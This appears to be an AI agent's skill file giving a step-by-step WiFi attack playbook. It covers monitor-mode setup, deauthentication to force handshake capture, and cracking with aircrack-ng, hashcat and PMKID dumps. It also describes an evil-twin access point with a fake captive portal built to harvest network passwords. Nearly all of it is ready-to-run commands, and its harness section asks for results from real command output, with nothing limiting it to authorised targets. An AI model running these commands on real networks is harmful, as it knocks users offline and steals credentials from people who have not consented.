---
name: wifi-attack
description: WiFi: monitor mode, handshake, PMKID, evil twin
---

# WiFi attacks

## Setup

- Card must support monitor mode: `airmon-ng check kill; airmon-ng start wlan0`
  (interface becomes `wlan0mon`).
- Scan: `airodump-ng wlan0mon` -- note BSSID, channel, client MACs.

## Capture and crack

- Handshake: `airodump-ng -c <ch> --bssid <ap> -w cap wlan0mon`, then
  force a reconnect: `aireplay-ng -0 3 -a <ap> -c <client> wlan0mon`.
- Crack: `aircrack-ng -w rockyou.txt cap-01.cap` or `hashcat -m 22000`.
- No client around: PMKID: `hcxdumptool -i wlan0mon -o dump.pcapng
  --enable_status=1`, then `hcxpcapngtool -o hash.22000 dump.pcapng`.

## Evil twin (credential capture)

1. `airbase-ng -e "<ap name>" -c <ch> wlan0mon` (or hostapd with the same
   SSID on a second adapter).
2. DHCP: `dnsmasq --dhcp-range=192.168.99.10,192.168.99.100,12h`, give the
   gateway your box, run a portal page on :80 that posts the PSK.
3. WPA handshake capture from the portal: the client tries to connect to
   the twin -- capture the handshake, then offline crack. A plain fake
   portal asking for the password grabs it directly when the client
   believes it is a captive portal.

## Output

BSSID, captured artifact, crack result or the captured key.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Done means the Output section above is filled from real command output, not
  summarised.
